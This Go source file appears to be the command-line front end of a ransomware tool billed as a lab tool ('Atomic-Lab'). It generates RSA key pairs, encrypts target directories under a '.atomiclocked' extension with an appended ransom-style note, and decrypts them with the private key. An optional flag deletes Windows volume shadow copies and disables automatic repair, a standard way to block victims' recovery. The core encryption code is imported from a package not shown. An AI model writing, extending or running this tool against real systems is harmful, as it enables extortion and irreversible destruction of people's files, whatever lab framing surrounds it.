// Command ransom is the Atomic-Lab file-encryption lab tool.
//
//	ransom keygen  -out keys/lab-private.pem -pub keys/lab-public.pem
//	ransom encrypt -dir <lab-target-dir> -pub keys/lab-public.pem [-ext .atomiclocked] [-note "custom text"] [-skip a.txt,b.txt]
//	ransom decrypt -dir <lab-target-dir> -key keys/lab-private.pem [-ext .atomiclocked]
//
// Only point -dir at a disposable lab directory, and keep the key files outside
// it: the private key is required to restore files. The public key file is
// skipped automatically if it lives inside the target; pass -skip for any
// other files that must stay untouched.
package main

import (
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"os/signal"
	"path/filepath"
	"strings"
	"syscall"

	"atomic-lab/internal/ransom"
)

func usage() {
	fmt.Fprintln(os.Stderr, "usage: ransom keygen|encrypt|decrypt [flags]")
	os.Exit(2)
}

func main() {
	if len(os.Args) < 2 {
		usage()
	}
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	switch os.Args[1] {
	case "keygen":
		fs := flag.NewFlagSet("keygen", flag.ExitOnError)
		out := fs.String("out", "lab-private.pem", "private key output path (keep secret; needed for recovery)")
		pubOut := fs.String("pub", "", "public key output path (optional)")
		bits := fs.Int("bits", 2048, "RSA key size (>=2048)")
		if err := fs.Parse(os.Args[2:]); err != nil {
			os.Exit(2)
		}
		key, err := ransom.GenerateKeyPair(*bits)
		if err != nil {
			fatal(err)
		}
		privPEM, err := ransom.EncodePrivateKeyPEM(key)
		if err != nil {
			fatal(err)
		}
		pubPEM, err := ransom.EncodePublicKeyPEM(&key.PublicKey)
		if err != nil {
			fatal(err)
		}
		if err := os.WriteFile(*out, privPEM, 0o600); err != nil {
			fatal(err)
		}
		if *pubOut != "" {
			if err := os.WriteFile(*pubOut, pubPEM, 0o644); err != nil {
				fatal(err)
			}
		}
		fmt.Printf("private_key=%s\npublic_key=%s\nfingerprint=%s\n", *out, *pubOut, ransom.KeyFingerprint(&key.PublicKey))
	case "encrypt":
		fs := flag.NewFlagSet("encrypt", flag.ExitOnError)
		dir := fs.String("dir", "", "target directory inside the disposable lab VM")
		pubPath := fs.String("pub", "", "RSA public key PEM path")
		ext := fs.String("ext", ransom.DefaultExt, "encrypted file extension")
		note := fs.String("note", "", "custom note text appended to the recovery note")
		maxSize := fs.Int64("max-file-size", ransom.DefaultMaxFileSize, "per-file size limit in bytes")
		skipList := fs.String("skip", "", "comma-separated base file names to leave unencrypted (in addition to the public key file)")
		disableRecovery := fs.Bool("disable-recovery", false, "Windows admin lab only: also delete volume shadow copies and disable automatic repair (best effort)")
		if err := fs.Parse(os.Args[2:]); err != nil {
			os.Exit(2)
		}
		pubPEM, err := os.ReadFile(*pubPath)
		if err != nil {
			fatal(err)
		}
		pub, err := ransom.ParsePublicKeyPEM(pubPEM)
		if err != nil {
			fatal(err)
		}
		skip := []string{filepath.Base(*pubPath)}
		for _, s := range strings.Split(*skipList, ",") {
			if s = strings.TrimSpace(s); s != "" {
				skip = append(skip, s)
			}
		}
		res, err := ransom.EncryptDir(ctx, ransom.EncryptOptions{TargetDir: *dir, Ext: *ext, NoteText: *note, MaxFileSize: *maxSize, SkipNames: skip, DisableRecovery: *disableRecovery}, pub)
		printJSON(res)
		if err != nil {
			fatal(err)
		}
	case "decrypt":
		fs := flag.NewFlagSet("decrypt", flag.ExitOnError)
		dir := fs.String("dir", "", "target directory containing encrypted files")
		keyPath := fs.String("key", "", "RSA private key PEM path")
		ext := fs.String("ext", ransom.DefaultExt, "encrypted file extension")
		if err := fs.Parse(os.Args[2:]); err != nil {
			os.Exit(2)
		}
		privPEM, err := os.ReadFile(*keyPath)
		if err != nil {
			fatal(err)
		}
		priv, err := ransom.ParsePrivateKeyPEM(privPEM)
		if err != nil {
			fatal(err)
		}
		res, err := ransom.DecryptDir(ctx, *dir, *ext, priv)
		printJSON(res)
		if err != nil {
			fatal(err)
		}
	default:
		usage()
	}
}

func printJSON(v any) {
	b, _ := json.MarshalIndent(v, "", "  ")
	fmt.Println(string(b))
}

func fatal(err error) {
	fmt.Fprintln(os.Stderr, "ransom:", err)
	os.Exit(1)
}
